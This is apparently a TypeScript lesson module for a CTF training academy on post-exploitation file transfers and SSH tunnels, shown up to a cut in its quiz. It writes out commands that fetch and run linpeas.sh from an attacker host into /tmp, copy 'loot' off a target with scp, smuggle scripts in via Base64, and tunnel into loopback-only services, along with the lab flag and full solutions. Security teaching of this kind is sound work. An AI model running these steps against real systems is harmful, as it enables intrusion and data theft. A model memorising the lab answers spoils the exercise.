import { ModuleItem, VirtualFileNode } from '../types/academy';

const MODULE_26_FILESYSTEM: Record<string, VirtualFileNode> = {
  home: {
    name: 'home',
    type: 'dir',
    permissions: 'drwxr-xr-x',
    owner: 'root',
    children: {
      cadet: {
        name: 'cadet',
        type: 'dir',
        permissions: 'drwxr-xr-x',
        owner: 'cadet',
        children: {
          'transfer_briefing.txt': {
            name: 'transfer_briefing.txt',
            type: 'file',
            permissions: '-rw-r--r--',
            owner: 'cadet',
            content:
              '=== MODULE 26 FILE TRANSFERS & SSH TUNNELS BRIEFING ===\n1. Check your VPN tunnel IP (tun0) using: ip a\n2. Check listening ports (including internal port 8080) using: ss -tuln\n3. Check writable /tmp staging directory using: ls -la /tmp\n4. Query the internal localhost web service using: curl http://127.0.0.1/internal-admin  (or curl http://127.0.0.1)'
          }
        }
      }
    }
  },
  tmp: {
    name: 'tmp',
    type: 'dir',
    permissions: 'drwxrwxrwt',
    owner: 'root',
    children: {
      'linpeas.sh': {
        name: 'linpeas.sh',
        type: 'file',
        permissions: '-rwxr-xr-x',
        owner: 'cadet',
        content: '#!/bin/bash\n# Transferred into world-writable /tmp via python3 -m http.server 8000 + wget!'
      },
      'tunnel_notes.txt': {
        name: 'tunnel_notes.txt',
        type: 'file',
        permissions: '-rw-r--r--',
        owner: 'cadet',
        content:
          'Internal Admin Portal discovered on 127.0.0.1:8080 (reachable locally via curl http://127.0.0.1/internal-admin or remotely via ssh -L 8080:127.0.0.1:8080 cadet@10.10.10.15).\nFlag: flag{file_transfer_and_ssh_tunnel_26}'
      }
    }
  }
};

export const STAGE9_MODULE_26: ModuleItem = {
  id: 'mod-26',
  stageId: 'stage-9',
  number: 26,
  title: 'Module 26: File Transfers & SSH Tunnels Intro',
  summary:
    'Move enumeration scripts and loot cleanly between your attack box and a target machine (Python HTTP server + wget/curl, scp, Base64, md5sum/sha256sum) and build SSH local port-forwarding tunnels (ssh -L) to reach 127.0.0.1 internal services.',
  unlocked: true,
  lessons: [
    {
      id: 'lesson-26-1',
      moduleId: 'mod-26',
      number: '26.1',
      title: 'File Transfers & SSH Tunnels Intro',
      subtitle:
        'Pass tools through a Python web window into /tmp, copy files over SSH with scp, and build an encrypted ssh -L bridge to internal-only 127.0.0.1 ports.',
      estimatedMinutes: 22,
      xp: 300,
      analogy: {
        objectTitle: 'Passing Tools Through a Open Window (File Transfer) & Building a Private Glass Bridge (`ssh -L`)',
        simpleStory:
          'Imagine you just climbed into a locked room (your target machine foothold), but your hands are empty and your heavy toolbox (`linpeas.sh`) is still sitting back in your car (your Linux attack box). **File transfer** is opening a temporary drive-thru window on your attack box (`python3 -m http.server 8000`) and reaching out from inside the target room (`wget` or `curl -O`) to pull your tools into `/tmp`. Once inside, you spot a secret VIP door marked "Locals Only — `127.0.0.1:8080`". Because outside visitors are blocked, **SSH Local Port Forwarding (`ssh -L`)** builds an encrypted glass bridge from your own laptop’s port `8080` straight through your SSH connection to the target’s internal `127.0.0.1:8080` door!',
        technicalStory:
          'Post-exploitation requires staging enumeration binaries onto target writable filesystems (`/tmp`, `/dev/shm`) via ephemeral HTTP listeners (`python3 -m http.server`), SSH copy (`scp`), or inline Base64 streams. When `ss -tuln` reveals services bound strictly to the loopback interface (`127.0.0.1`), SSH local port forwarding (`ssh -L local_port:127.0.0.1:remote_port`) multiplexes local TCP traffic over the encrypted SSH channel to reach the loopback socket.',
        mappings: [
          {
            realWorld: 'Pop-Up Drive-Thru Window on Your AttackBox',
            cyberTerm: '`python3 -m http.server 8000`',
            plainMeaning:
              'Turns your current AttackBox folder into a temporary web server on port 8000 so the target machine can download files from you.'
          },
          {
            realWorld: 'Reaching Out to Grab a File from the Window',
            cyberTerm: '`wget <url>` & `curl -O <url>`',
            plainMeaning:
              'Run on the target machine (inside `/tmp`) to download a file from your AttackBox’s `tun0` VPN IP address.'
          },
          {
            realWorld: 'Armored Courier Van Running Over SSH',
            cyberTerm: '`scp` (Secure Copy)',
            plainMeaning:
              'Copies files either TO the target or FROM the target over port 22 whenever you have working SSH login credentials.'
          },
          {
            realWorld: 'Reading a Tool Aloud as Plain Letters & Numbers',
            cyberTerm: 'Base64 Copy-Paste Trick (`base64 -w 0` / `base64 -d`)',
            plainMeaning:
              'Turns a small script into one long text string you can copy-paste directly into a terminal when firewalls block web downloads.'
          },
          {
            realWorld: 'Private Glass Bridge to a "Locals-Only" Room',
            cyberTerm: '`ssh -L 8080:127.0.0.1:8080 user@target`',
            plainMeaning:
              'Forwards port 8080 on your own computer through SSH straight to `127.0.0.1:8080` inside the target server.'
          }
        ]
      },
      cyberLinuxBridge: {
        title: 'Why `/tmp`, Your `tun0` VPN IP, and `127.0.0.1` in `ss -tuln` Make or Break CTF Post-Exploitation',
        whyItMattersSimple:
          'When you land a web foothold (like `www-data`), you usually cannot save files inside `/var/www/html` because you do not own that folder—so always `cd /tmp` or `cd /dev/shm` first, which are world-writable on every Linux system! Next, when you start `python3 -m http.server 8000` on your AttackBox, the target machine MUST connect to your `tun0` VPN IP (`10.9.x.x` from `ip a`), never `127.0.0.1` or `192.168.x.x`. Finally, always check `ss -tuln` on the target: any port listening on `127.0.0.1` (like `127.0.0.1:8080`) was invisible to your outside Nmap scan and is waiting for you to tunnel in with `ssh -L`!',
        whyItMattersTechnical:
          '`/tmp` (on disk) and `/dev/shm` (in-memory `tmpfs`) carry `drwxrwxrwt` (`1777`) permissions, permitting unprivileged users to stage payloads. Network routing between a CTF target VM and your AttackBox traverses the OpenVPN `tun0` subnet (`10.8.0.0/16` or `10.9.0.0/16`). Loopback-bound services (`127.0.0.1:<port>`) drop external packets at the kernel interface check, requiring local access or an SSH `-L` tunnel.',
        topTargets: [
          {
            artifact: 'World-Writable Staging Folders (`/tmp` & `/dev/shm`)',
            locationExample: 'cd /tmp && wget http://10.9.1.23:8000/linpeas.sh',
            hackerUse:
              'Provides a guaranteed writable directory for downloading `linpeas.sh` or exploit scripts when `/home` or `/var/www` is read-only.',
            defenderFix:
              'Mount `/tmp` and `/dev/shm` with the `noexec,nosuid,nodev` mount options in `/etc/fstab` to prevent direct binary execution.'
          },
          {
            artifact: 'AttackBox OpenVPN Interface (`tun0`)',
            locationExample: 'ip a  -->  inet 10.9.1.23/17 scope global tun0',
            hackerUse:
              'Supplies the exact IP address the target machine needs in `wget http://<tun0-ip>:8000/file` to reach your Python server.',
            defenderFix:
              'Enforce egress firewall rules (`ufw deny out`) on production servers so compromised hosts cannot pull tools from external IPs.'
          },
          {
            artifact: 'Loopback-Only Internal Web/DB Services (`127.0.0.1:8080`)',
            locationExample: 'ss -tuln  -->  127.0.0.1:8080',
            hackerUse:
              'Exposes internal admin panels (Jenkins, phpMyAdmin, debug APIs) hidden from external Nmap scans that can be reached via `ssh -L`.',
            defenderFix:
              'Require strong authentication even on `127.0.0.1` services and restrict SSH tunneling with `AllowTcpForwarding no` in `/etc/ssh/sshd_config`.'
          }
        ]
      },
      visualModel: {
        title: 'The 4 Beginner File Transfer Methods & How SSH Local Port Forwarding (`ssh -L`) Works',
        type: 'ctf-vpn-bridge',
        subtitleSimple:
          'Click through the 4 steps below to master Python HTTP + `wget`/`curl`, `scp`, Base64 copy-paste, `md5sum`/`sha256sum` verification, and the visual `ssh -L` glass bridge.',
        subtitleTechnical:
          'Step-by-step architecture for HTTP staging, SSH file transport (`scp`), Base64 encoding/decoding, cryptographic checksum verification, and SSH local port forwarding.',
        steps: [
          {
            id: 'step-26-1',
            actor: 'Step 1 · Method #1 (The #1 CTF Combo)',
            label: 'Python HTTP Server (AttackBox) + `wget` or `curl -O` (Target `/tmp`)',
            simpleDesc:
              'This is the #1 file transfer combo used in 90% of CTFs. Step A: On your AttackBox, `cd` into the folder holding your tool and run `python3 -m http.server 8000` to open a web server on door 8000. Step B: On the target machine, move into a writable folder (`cd /tmp`) and pull the file using your AttackBox’s `tun0` IP: either `wget http://10.9.1.23:8000/linpeas.sh` OR `curl -O http://10.9.1.23:8000/linpeas.sh`. Notice the capital `-O` in `curl -O`—without `-O`, `curl` just dumps the file text onto your screen instead of saving it to a file!',
            technicalDesc:
              'Python’s `http.server` module binds an HTTP daemon to `0.0.0.0:8000` serving the current working directory. On the target host, `wget` writes the response payload to disk by default, whereas `curl` requires `-O` (remote filename) or `-o <file>` to write to disk instead of `stdout`.',
            packetOrCommandPreview:
              '=== STEP A: ON YOUR ATTACKBOX (Open the Window on Port 8000) ===\n$ ip a                        # Check your tun0 VPN IP -> 10.9.1.23\n$ python3 -m http.server 8000\nServing HTTP on 0.0.0.0 port 8000 (http://0.0.0.0:8000/) ...\n\n=== STEP B: ON THE TARGET MACHINE (Move to /tmp & Pull the File) ===\n$ cd /tmp\n$ wget http://10.9.1.23:8000/linpeas.sh\n# OR using curl (Capital -O saves to a file with the same name!):\n$ curl -O http://10.9.1.23:8000/linpeas.sh\n$ chmod +x linpeas.sh'
          },
          {
            id: 'step-26-2',
            actor: 'Step 2 · Methods #2, #3 & #4',
            label: '`scp` Over SSH, Base64 Copy-Paste Trick & `sha256sum` Integrity Check',
            simpleDesc:
              'What if you already have an SSH username and password (or key)? Use **`scp` (Secure Copy)** right from your AttackBox! `scp` always works as `scp <FROM> <TO>`: upload a tool with `scp tool.sh user@10.10.10.15:/tmp/`, or download loot to your current folder (`.`) with `scp user@10.10.10.15:/home/user/backup.zip .`. What if a firewall blocks all downloads? Use the **Base64 Copy-Paste Trick**: turn the file into plain text on your AttackBox (`base64 -w 0 script.sh`), copy the string, and decode it on the target (`echo "<string>" | base64 -d > script.sh`). Finally, run **`md5sum`** or **`sha256sum`** on both machines—if the fingerprint strings match, your file arrived 100% intact!',
            technicalDesc:
              '`scp` transfers files over an authenticated SSH session (`scp <source> <destination>`). For air-gapped or egress-filtered shells, `base64 -w 0` encodes binary/script data into a single-line ASCII string that can be pasted through `stdin` and reconstructed with `base64 -d`. Compare `md5sum` or `sha256sum` digests on both ends to rule out truncation.',
            packetOrCommandPreview:
              '=== METHOD #2: SCP (Secure Copy Over SSH — Always "scp <FROM> <TO>") ===\nUpload TO target:     $ scp tool.sh user@10.10.10.15:/tmp/\nDownload FROM target: $ scp user@10.10.10.15:/home/user/backup.zip .\n\n=== METHOD #3: BASE64 COPY-PASTE (When Firewalls Block Traffic) ===\nOn AttackBox: $ base64 -w 0 script.sh\n              IyEvYmluL2Jhc2gKZWNobyAiSGVsbG8iCg==\nOn Target:    $ echo "IyEvYmluL2Jhc2gKZWNobyAiSGVsbG8iCg==" | base64 -d > script.sh\n\n=== METHOD #4: VERIFYING INTEGRITY (Confirm Zero Corruption) ===\n$ sha256sum linpeas.sh   (or: md5sum linpeas.sh)\n8f434346648f6b96df89dda901c5176b10a6d83961dd3c1ac88b59b2dc327aa4  linpeas.sh'
          },
          {
            id: 'step-26-3',
            actor: 'Step 3 · Spotting Hidden Doors with `ss -tuln`',
            label: 'Why `127.0.0.1:8080` Is Invisible to Nmap from the Outside',
            simpleDesc:
              'When you ran Nmap from your AttackBox at the start of the room, you only saw Port 22 (SSH) and Port 80 (HTTP). Why? Because once you log into the target and run `ss -tuln`, you see a secret third line: `tcp LISTEN 0 128 127.0.0.1:8080`. Remember from Module 23 that `0.0.0.0` means "open to everyone outside", whereas `127.0.0.1` means "Localhost ONLY—only programs standing inside this exact computer are allowed through Door 8080!"',
            technicalDesc:
              'A socket bound to `127.0.0.1:8080` is attached exclusively to the loopback interface (`lo`). External TCP SYN packets arriving on `eth0` (`10.10.10.15:8080`) are rejected by the kernel because no socket is bound to `10.10.10.15:8080` or `0.0.0.0:8080`.',
            packetOrCommandPreview:
              '$ ss -tuln\nNetid State  Recv-Q Send-Q Local Address:Port Peer Address:Port\ntcp   LISTEN 0      128          0.0.0.0:22        0.0.0.0:*     <-- Visible to outside Nmap\ntcp   LISTEN 0      511                *:80              *:*     <-- Visible to outside Nmap\ntcp   LISTEN 0      128        127.0.0.1:8080      0.0.0.0:*     <-- HIDDEN! Locals-Only (127.0.0.1)!'
          },
          {
            id: 'step-26-4',
            actor: 'Step 4 · SSH Local Port Forwarding (`ssh -L`)',
            label: 'Visual Flow Card: `Your Browser` -> `[Encrypted SSH Tunnel]` -> `Target 127.0.0.1:8080`',
            simpleDesc:
              'How do you open the target’s internal `127.0.0.1:8080` web dashboard in your own AttackBox browser? You run `ssh -L 8080:127.0.0.1:8080 user@10.10.10.15` on your AttackBox! Memorize the 3 parts separated by colons (`:`): **First (`8080`)** = the port door to open on YOUR own AttackBox. **Second (`127.0.0.1`)** = the internal address from the target’s point of view. **Third (`8080`)** = the internal port on the target. Now just open `http://localhost:8080` on your own machine and your traffic rides straight through the encrypted SSH tunnel into the target’s secret dashboard!',
            technicalDesc:
              '`ssh -L [bind_address:]local_port:destination_host:destination_port user@ssh_server` binds `local_port` on the SSH client, encapsulates incoming TCP streams inside the SSH connection (TCP/22), and instructs the remote `sshd` to connect to `destination_host:destination_port` from the server’s perspective.',
            packetOrCommandPreview:
              '=== VISUAL FLOW CARD: SSH LOCAL PORT FORWARDING (ssh -L) ===\nCommand run on YOUR AttackBox:\n$ ssh -L 8080:127.0.0.1:8080 user@10.10.10.15\n         ^^^^ ^^^^^^^^^ ^^^^ \n          |       |       +-- 3. Target\'s Internal Port (8080)\n          |       +---------- 2. Target\'s Internal Address (127.0.0.1)\n          +------------------ 1. My Local AttackBox Port (8080)\n\n[Your Browser: http://localhost:8080] ===> [Encrypted SSH Tunnel (Port 22)] ===> [Target: 127.0.0.1:8080]'
          }
        ]
      },
      commands: [
        {
          level: 'Baby Step',
          title: 'Serve Files from Your AttackBox (`python3 -m http.server`) & Pull with `wget` or `curl -O`',
          fullCommand: 'python3 -m http.server 8000 && wget http://10.9.1.23:8000/tool.sh && curl -O http://10.9.1.23:8000/tool.sh',
          summarySimple:
            'Starts a temporary web server on port 8000 on your AttackBox (`python3 -m http.server 8000`), and shows both ways to download `tool.sh` onto the target machine using your `tun0` VPN IP (`wget` or `curl -O`).',
          summaryTechnical:
            'Launches Python’s built-in HTTP server module on TCP port 8000 and demonstrates file retrieval via `wget` and `curl -O` over the `tun0` VPN interface (`10.9.1.23`).',
          sampleOutput:
            'Serving HTTP on 0.0.0.0 port 8000 (http://0.0.0.0:8000/) ...\n--2026-12-10 10:22:01--  http://10.9.1.23:8000/tool.sh\nConnecting to 10.9.1.23:8000... connected.\nHTTP request sent, awaiting response... 200 OK\nSaving to: \'tool.sh\'',
          tokens: [
            {
              part: 'python3 -m http.server 8000',
              role: 'command',
              simpleMeaning:
                'Runs Python 3’s built-in `http.server` module (`-m`) on port `8000`, turning your current AttackBox folder into a download server.',
              technicalMeaning: 'Invokes the standard library `http.server` module bound to `0.0.0.0:8000`.'
            },
            {
              part: '&&',
              role: 'operator',
              simpleMeaning:
                'Separates the AttackBox server command from the target download command in this reference.',
              technicalMeaning: 'Logical AND operator.'
            },
            {
              part: 'wget',
              role: 'command',
              simpleMeaning:
                'Stands for "Web Get"—downloads a file from a web URL and automatically saves it to your current folder.',
              technicalMeaning: 'Non-interactive network downloader writing HTTP response bodies to disk.'
            },
            {
              part: 'http://10.9.1.23:8000/tool.sh',
              role: 'argument',
              simpleMeaning:
                'The URL pointing to your AttackBox’s `tun0` VPN IP (`10.9.1.23`), port `8000`, and the filename `tool.sh`.',
              technicalMeaning: 'Source HTTP URI on the attacker’s `tun0` interface.'
            },
            {
              part: '&&',
              role: 'operator',
              simpleMeaning:
                'Shows the alternative `curl -O` download command.',
              technicalMeaning: 'Logical AND operator.'
            },
            {
              part: 'curl -O',
              role: 'flag',
              simpleMeaning:
                'Capital `-O` tells `curl` to SAVE the downloaded file to disk using its original filename (instead of printing it to the screen!).',
              technicalMeaning: '`--remote-name` flag instructing `curl` to write output to a local file matching the URL basename.'
            },
            {
              part: 'http://10.9.1.23:8000/tool.sh',
              role: 'argument',
              simpleMeaning:
                'The same AttackBox download URL fetched by `curl -O`.',
              technicalMeaning: 'Target HTTP URI.'
            }
          ]
        },
        {
          level: 'Real Usage',
          title: 'Download Loot Safely Over SSH Using `scp` (Secure Copy)',
          fullCommand: 'scp user@10.10.10.15:/var/backups/db.bak .',
          summarySimple:
            'Connects to `10.10.10.15` as `user` over encrypted SSH and copies `/var/backups/db.bak` from the remote target straight into your current AttackBox folder (`.`).',
          summaryTechnical:
            'Executes an SSH-authenticated remote-to-local file transfer copying `/var/backups/db.bak` from `10.10.10.15` into the local working directory (`.`).',
          sampleOutput:
            'user@10.10.10.15\'s password: \ndb.bak                                        100%   42KB   1.8MB/s   00:00',
          tokens: [
            {
              part: 'scp',
              role: 'command',
              simpleMeaning:
                'Stands for "Secure Copy"—copies files across the network through an encrypted SSH connection (`scp <FROM> <TO>`).',
              technicalMeaning: 'OpenSSH file transfer client.'
            },
            {
              part: 'user@10.10.10.15:/var/backups/db.bak',
              role: 'argument',
              simpleMeaning:
                'The `<FROM>` source: log in as `user` on target `10.10.10.15`, followed by a colon (`:`) and the exact file path `/var/backups/db.bak`.',
              technicalMeaning: 'Remote source specification (`user@host:/path/to/file`).'
            },
            {
              part: '.',
              role: 'argument',
              simpleMeaning:
                'The `<TO>` destination: a single dot (`.`) in Linux means "save it right here inside my current working directory!"',
              technicalMeaning: 'Local destination path resolving to `$PWD`.'
            }
          ]
        },
        {
          level: 'CTF Power Move',
          title: 'Build an SSH Local Port Forwarding Tunnel (`ssh -L`) to Reach Internal `127.0.0.1:8080`',
          fullCommand: 'ssh -L 8080:127.0.0.1:8080 user@10.10.10.15',
          summarySimple:
            'Opens port `8080` on your own AttackBox and tunnels any traffic sent to `localhost:8080` through encrypted SSH (Port 22) straight into the target’s internal-only `127.0.0.1:8080` web server.',
          summaryTechnical:
            'Establishes an SSH session to `user@10.10.10.15` with local port forwarding (`-L`), binding local TCP port `8080` and forwarding connections to `127.0.0.1:8080` on the remote host.',
          sampleOutput:
            'user@10.10.10.15\'s password: \nWelcome to Ubuntu 22.04.4 LTS\n[SSH Local Tunnel Active: Open http://localhost:8080 on your AttackBox to view target\'s 127.0.0.1:8080!]',
          tokens: [
            {
              part: 'ssh',
              role: 'command',
              simpleMeaning:
                'Starts the encrypted Secure Shell client.',
              technicalMeaning: 'Invokes the OpenSSH client binary.'
            },
            {
              part: '-L',
              role: 'flag',
              simpleMeaning:
                'Stands for "Local Port Forwarding"—tells SSH to open a local door on your own computer and tunnel it to the remote target.',
              technicalMeaning: 'Configures local TCP port forwarding (`-L local_port:target_host:target_port`).'
            },
            {
              part: '8080:127.0.0.1:8080',
              role: 'argument',
              simpleMeaning:
                'Decode the 3 parts: First `8080` = My Local Port on my AttackBox; `127.0.0.1` = Target’s Internal Loopback IP; Second `8080` = Target’s Internal Port.',
              technicalMeaning: 'Forwarding specification mapping local `127.0.0.1:8080` to remote `127.0.0.1:8080`.'
            },
            {
              part: 'user@10.10.10.15',
              role: 'argument',
              simpleMeaning:
                'The SSH account (`user`) and external IP address (`10.10.10.15`) of the target machine that anchors the other end of the tunnel.',
              technicalMeaning: 'Remote SSH gateway user and host address.'
            }
          ]
        }
      ],
      annotatedOutputs: [
        {
          id: 'mod26-out-httpserver',
          title: 'Reading `python3 -m http.server 8000` (AttackBox File Server Log)',
          command: 'python3 -m http.server 8000',
          contextSimple:
            'When you run `python3 -m http.server 8000` on your AttackBox, watch the terminal: the moment the target downloads your file, a `200` log line appears right before your eyes!',
          contextTechnical:
            'Monitoring Python `http.server` access logs for successful HTTP `GET` `200` transfers.',
          lines: [
            {
              line: 'Serving HTTP on 0.0.0.0 port 8000 (http://0.0.0.0:8000/) ...',
              annotationSimple:
                'Confirms your AttackBox is now serving the current folder on Port `8000` across all interfaces (`0.0.0.0`, including your `tun0` VPN IP!).',
              annotationTechnical:
                'HTTP listener bound to wildcard `0.0.0.0:8000`.'
            },
            {
              line: '10.10.10.15 - - [10/Dec/2026 10:22:01] "GET /linpeas.sh HTTP/1.1" 200 -',
              annotationSimple:
                'Proof that the transfer worked! Target `10.10.10.15` requested `/linpeas.sh` and received `200` (OK). Press `Ctrl+C` to close your server when done.',
              annotationTechnical:
                'Standard Common Log Format entry confirming target `10.10.10.15` retrieved `/linpeas.sh` with HTTP status `200`.'
            }
          ]
        },
        {
          id: 'mod26-out-wget',
          title: 'Reading `wget http://10.9.1.23:8000/linpeas.sh` (Target Machine Download)',
          command: 'wget http://10.9.1.23:8000/linpeas.sh',
          contextSimple:
            'On the target machine (inside `/tmp`), `wget` shows every step of connecting to your AttackBox’s `tun0` IP (`10.9.1.23`) and saving the file.',
          contextTechnical:
            'Analyzing GNU Wget connection, HTTP status verification, and local file output.',
          lines: [
            {
              line: '--2026-12-10 10:22:01--  http://10.9.1.23:8000/linpeas.sh\nConnecting to 10.9.1.23:8000... connected.',
              annotationSimple:
                'Shows the target reaching back through the VPN tunnel to your AttackBox IP `10.9.1.23` on port `8000`.',
              annotationTechnical:
                'TCP 3-way handshake completed to attacker `tun0` endpoint `10.9.1.23:8000`.'
            },
            {
              line: 'HTTP request sent, awaiting response... 200 OK\nLength: 849210 (829K) [text/x-sh]',
              annotationSimple:
                '`200 OK` means the file was found on your AttackBox! Always check that `Length:` is not `0` (or an HTML 404 error page).',
              annotationTechnical:
                'HTTP `200 OK` response header with `Content-Length: 849210` bytes.'
            },
            {
              line: 'Saving to: \'linpeas.sh\'\nlinpeas.sh          100%[===================>] 829.31K  4.12MB/s    in 0.2s',
              annotationSimple:
                '`Saving to: \'linpeas.sh\'` confirms the script is now saved on disk! Just run `chmod +x linpeas.sh` and `./linpeas.sh`.',
              annotationTechnical:
                'Payload written to `./linpeas.sh` in the current working directory (`/tmp`).'
            }
          ]
        },
        {
          id: 'mod26-out-ss-loopback',
          title: 'Reading `ss -tuln` (Spotting an Internal-Only `127.0.0.1:8080` Service)',
          command: 'ss -tuln',
          contextSimple:
            'Compare the `Local Address:Port` column below: `0.0.0.0:22` is open to the outside network, while `127.0.0.1:8080` is locked to localhost only!',
          contextTechnical:
            'Differentiating wildcard socket bindings (`0.0.0.0`) from loopback-restricted bindings (`127.0.0.1`).',
          lines: [
            {
              line: 'Netid State  Recv-Q Send-Q Local Address:Port Peer Address:Port Process\ntcp   LISTEN 0      128          0.0.0.0:22        0.0.0.0:*',
              annotationSimple:
                '`0.0.0.0:22` means SSH is open on all network cards—so you can connect to it from your AttackBox.',
              annotationTechnical:
                'Wildcard IPv4 listener on TCP/22.'
            },
            {
              line: 'tcp   LISTEN 0      128        127.0.0.1:8080      0.0.0.0:*',
              annotationSimple:
                'Look at `127.0.0.1:8080`! Because it is bound to `127.0.0.1`, outside scans never saw it. Use `curl http://127.0.0.1:8080` locally or tunnel in with `ssh -L 8080:127.0.0.1:8080 user@target`!',
              annotationTechnical:
                'Loopback-bound listener on TCP/8080 requiring local querying or SSH `-L` port forwarding.'
            }
          ]
        }
      ],
      ctfBridge: {
        roomName: 'Staging Tools in /tmp & Tunneling Into Internal Admin Portals',
        platform: 'TryHackMe',
        scenarioSimple:
          'You land on `10.10.10.15` as `cadet`. You verify your VPN tunnel IP with `ip a`, inspect listening sockets with `ss -tuln` to spot Port 8080, check the files staged inside `/tmp` with `ls -la /tmp`, and query the internal web service (`curl http://127.0.0.1/internal-admin` or `cat /tmp/tunnel_notes.txt`) to capture the flag!',
        scenarioTechnical:
          'Verify network interfaces (`ip a`), audit listening TCP sockets (`ss -tuln`), inspect `/tmp` staged artifacts (`ls -la /tmp`), and query the internal web route (`curl http://127.0.0.1/internal-admin`).',
        clueToLookFor:
          'Check `ss -tuln` for port `8080`, inspect `/tmp` with `ls -la /tmp`, and run `curl http://127.0.0.1/internal-admin` (or `cat /tmp/tunnel_notes.txt`).',
        numberOneMistake:
          'Running `wget http://127.0.0.1:8000/linpeas.sh` on the target machine (which tells the target to download from ITSELF!) instead of using your AttackBox’s `tun0` VPN IP (`wget http://10.9.1.23:8000/linpeas.sh`), or forgetting `-O` in `curl -O`!',
        proTip:
          'Always check `pwd` before downloading files on a target machine—running `cd /tmp` first guarantees you won’t hit `Permission denied` when `wget` tries to save the file.'
      },
      lab: {
        id: 'lab-26-1',
        title: 'Micro-Lab 26: Check Your tun0 IP, Spot Port 8080 in ss -tuln & Query the Internal Admin Portal',
        scenarioSimple:
          'Use the simulated terminal below (with 100% supported commands `ip a`, `ss -tuln`, `ls`, `cat`, and `curl`) to complete your post-exploitation checklist: (1) check your `tun0` VPN address with `ip a`, (2) check active listening ports (including port `8080`) with `ss -tuln`, and (3) inspect the staged files in `/tmp` (`ls -la /tmp` and `cat /tmp/tunnel_notes.txt`) or query the internal portal (`curl http://127.0.0.1/internal-admin`) to claim your flag!',
        scenarioTechnical:
          'Enumerate `tun0` interface addressing (`ip a`), inspect local listening sockets (`ss -tuln`), check `/tmp` staging artifacts (`ls -la /tmp`), and query `http://127.0.0.1/internal-admin` via `curl` to retrieve the verification flag.',
        targetIp: '10.10.10.15',
        initialDir: '/home/cadet',
        username: 'cadet',
        hostname: 'cyberforge-tunnellab',
        flagValue: 'flag{file_transfer_and_ssh_tunnel_26}',
        xpReward: 300,
        objectives: [
          {
            id: 'obj-26-1',
            label: 'Check your `tun0` VPN IP address (`ip a`)',
            checkCommandOrOutput: 'ip a|tun0|10.9.1.23'
          },
          {
            id: 'obj-26-2',
            label: 'Check listening ports to spot Port 8080 (`ss -tuln`) or inspect `/tmp` (`ls -la /tmp`)',
            checkCommandOrOutput: 'ss -tuln|8080|ls -la /tmp|ls /tmp'
          },
          {
            id: 'obj-26-3',
            label: 'Query the internal portal (`curl http://127.0.0.1/internal-admin` or `cat /tmp/tunnel_notes.txt`) and submit the flag',
            checkCommandOrOutput: 'curl http://127.0.0.1|cat /tmp/tunnel_notes.txt|flag{file_transfer_and_ssh_tunnel_26}'
          }
        ],
        hints: [
          'Hint 1: Type `ip a` to verify your `tun0` IP (`10.9.1.23`), then type `ss -tuln` to see the listening ports (including port `8080`).',
          'Hint 2: Check the world-writable `/tmp` folder by running `ls -la /tmp` and `cat /tmp/tunnel_notes.txt`.',
          'Full Working Solution: Run `ip a`, then `ss -tuln`, and finally `curl http://127.0.0.1/internal-admin` (or `cat /tmp/tunnel_notes.txt`). Copy `flag{file_transfer_and_ssh_tunnel_26}` and submit it below!'
        ],
        filesystem: MODULE_26_FILESYSTEM,
        simulatedNetwork: {
          ports: [
            {
              port: 22,
              protocol: 'tcp',
              state: 'open',
              service: 'ssh',
              version: 'OpenSSH 8.9p1 Ubuntu 3ubuntu0.6',
              beginnerNote: 'Door 22: SSH Remote Terminal'
            },
            {
              port: 80,
              protocol: 'tcp',
              state: 'open',
              service: 'http',
              version: 'Apache httpd 2.4.52 ((Ubuntu))',
              beginnerNote: 'Door 80: Public Web Server'
            },
            {
              port: 8080,
              protocol: 'tcp',
              state: 'open',
              service: 'http-alt',
              version: 'Internal Admin Dashboard (127.0.0.1:8080)',
              beginnerNote: 'Door 8080: Internal Localhost Admin Portal'
            }
          ],
          httpRoutes: {
            '/': {
              status: 200,
              statusText: 'OK',
              headers: {
                Server: 'Apache/2.4.52 (Ubuntu)',
                'Content-Type': 'text/html; charset=UTF-8'
              },
              body: '<html><body><h1>Internal Node 127.0.0.1</h1><p>Admin Route: /internal-admin</p><p>Flag: flag{file_transfer_and_ssh_tunnel_26}</p></body></html>'
            },
            '/internal-admin': {
              status: 200,
              statusText: 'OK',
              headers: {
                Server: 'Internal-Admin-Dashboard/1.0 (127.0.0.1:8080)',
                'Content-Type': 'text/html; charset=UTF-8'
              },
              body: '=== INTERNAL ADMIN DASHBOARD (127.0.0.1:8080) ===\nAccess: Localhost / SSH -L Tunnel Only\nVerification Flag: flag{file_transfer_and_ssh_tunnel_26}'
            }
          }
        }
      },
      quizQuestion: {
        question:
          'You run `ss -tuln` on a target Linux server and discover `127.0.0.1:8080` in the `LISTEN` state. Which command run on YOUR AttackBox builds an SSH local port-forwarding tunnel so you can visit `http://localhost:8080` in your browser?',
        options: [
          '`ssh -L 8080:127.0.0.1:8080 user@10.10.10.15`',
          '`wget http://127.0.0.1:8080`',
          '`python3 -m http.server 8080`',
          '`scp 8080 user@10.10.10.15:/tmp`'
        ],
        correctIndex: 0,
        explanation:
          'Spot on! `ssh -L 8080:127.0.0.1:8080 user@10.10.10.15` opens port 8080 on your AttackBox and tunnels traffic through SSH straight to `127.0.0.1:8080` on the target.'
      },
      quizQuestions: [
        {
          question:
            '[Pick the Right Command 1 of 4] You caught a basic reverse shell on a target machine (no SSH password yet) and want to transfer `linpeas.sh` from your AttackBox (`tun0` IP `10.9.1.23`) into the target’s `/tmp` folder. Which command pair do you use?',
          options: [
            'On AttackBox: `python3 -m http.server 8000` -> On Target (in `/tmp`): `wget http://10.9.1.23:8000/linpeas.sh`',
            'On Target: `wget http://127.0.0.1:8000/linpeas.sh`',
            'On AttackBox: `ssh -L 8000:127.0.0.1:8000 user@10.10.10.15`',
            'On Target: `md5sum linpeas.sh`'
          ],
          correctIndex: 0,
          explanation:
            'Bingo! Opening `python3 -m http.server 8000` on your AttackBox and running `wget http://10.9.1.23:8000/linpeas.sh` inside `/tmp` on the target is the #1 CTF file-transfer combo.'
        },
        {
          question:
            '[Pick the Right Command 2 of 4] You already have valid SSH credentials (`cadet@10.10.10.15`) and want to download `/var/backups/db.bak` from the target directly into your current AttackBox folder (`.`). Which command is fastest and cleanest?',
          options: [
            '`scp cadet@10.10.10.15:/var/backups/db.bak .`',
            '`scp . cadet@10.10.10.15:/var/backups/db.bak`',
            '`python3 -m http.server 22`',
            '`curl -I http://10.10.10.15`'
          ],
          correctIndex: 0,
          explanation:
            'Exactly! Since you already have SSH credentials, `scp <FROM> <TO>` (`scp cadet@10.10.10.15:/var/backups/db.bak .`) downloads the file over encrypted SSH in one command.'
        },
        {
          question:
